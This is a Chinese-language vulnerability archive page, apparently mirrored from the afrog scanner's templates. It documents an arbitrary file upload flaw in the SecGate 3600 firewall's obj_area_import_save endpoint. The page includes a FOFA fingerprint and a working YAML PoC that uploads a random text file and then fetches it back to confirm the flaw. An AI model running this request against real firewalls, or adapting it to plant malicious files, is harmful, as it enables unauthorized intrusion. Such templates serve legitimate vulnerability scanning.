---
title: 'secworld-secgate3600-obj-area-import-save-fileupload: 网神SecGate 3600 防火墙obj_area_import_save任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 网神SecGate 3600
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secgate3600-obj-area-import-save-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/oHl9nzl9k5W9Y7Ezj-XJ5V5H2Zz-oGV9XKe9cQTbZP87T5M7h6x5HXTRj41I79uWc0GHXPfcR8ycrwrL9KANetqV7QtMIxC6NtOXMImSKS1TYZpiqJXkft-a4GOWfq-3cUz_vcM-ADRFSOaoFxDcAA4h7bV3l83w2FcAQXaKVAHgArHpt8xVg3Hn4KrvBw
references:
- https://huaweicloud.csdn.net/64f97f2587b26b6585a1e7d8.html
- http://download.csdn.net/blog/column/12593339/137400743
- https://www.ddpoc.com/DVB-2023-5835.html
- https://github.com/zan8in/pocwiki/blob/main/%E7%BD%91%E7%A5%9E%E9%98%B2%E7%81%AB%E5%A2%99_app_av_import_save%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/21401eb1-5210-43b6-843c-2910c5d54f7d
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17664417.html
- https://blog.csdn.net/qq_39342001/article/details/136778933
---

# secworld-secgate3600-obj-area-import-save-fileupload: 网神SecGate 3600 防火墙obj_area_import_save任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oHl9nzl9k5W9Y7Ezj-XJ5V5H2Zz-oGV9XKe9cQTbZP87T5M7h6x5HXTRj41I79uWc0GHXPfcR8ycrwrL9KANetqV7QtMIxC6NtOXMImSKS1TYZpiqJXkft-a4GOWfq-3cUz_vcM-ADRFSOaoFxDcAA4h7bV3l83w2FcAQXaKVAHgArHpt8xVg3Hn4KrvBw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：网神SecGate 3600
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: fid="1Lh1LHi6yfkhiO83I59AYg=="

## PoC

```yaml
id: secworld-secgate3600-obj-area-import-save-fileupload

info:
  name: 网神SecGate 3600 防火墙obj_area_import_save任意文件上传漏洞
  author: Observer
  severity: critical
  verified: true
  description: |
    FOFA: fid="1Lh1LHi6yfkhiO83I59AYg=="
  tags: secworld,fileupload
  created: 2023/12/07

set:
  randstr: randomLowercase(8)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /?g=obj_area_import_save
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"MAX_FILE_SIZE\"\r\n\
        \r\n\
        10000000\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"upfile\"; filename=\"{{randstr}}.txt\"\r\n\
        Content-Type: text/plain\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"submit_post\"\r\n\
        \r\n\
        obj_app_upfile\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"__hash__\"\r\n\
        \r\n\
        0b9d6b1ab7479ab69d9f71b05e0e9445\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 302 
  r1:
    request:
      method: GET
      path: /attachements/{{randstr}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_secworld-secgate3600-obj-area-import-save-fileupload-网神secgate-3600-防火墙obj-area-import-sav.yaml`](../../pocs/2025/2025_secworld-secgate3600-obj-area-import-save-fileupload-网神secgate-3600-防火墙obj-area-import-sav.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secgate3600-obj-area-import-save-fileupload.yaml
- https://huaweicloud.csdn.net/64f97f2587b26b6585a1e7d8.html
- http://download.csdn.net/blog/column/12593339/137400743
- https://www.ddpoc.com/DVB-2023-5835.html
- https://github.com/zan8in/pocwiki/blob/main/%E7%BD%91%E7%A5%9E%E9%98%B2%E7%81%AB%E5%A2%99_app_av_import_save%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/21401eb1-5210-43b6-843c-2910c5d54f7d
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17664417.html
- https://blog.csdn.net/qq_39342001/article/details/136778933
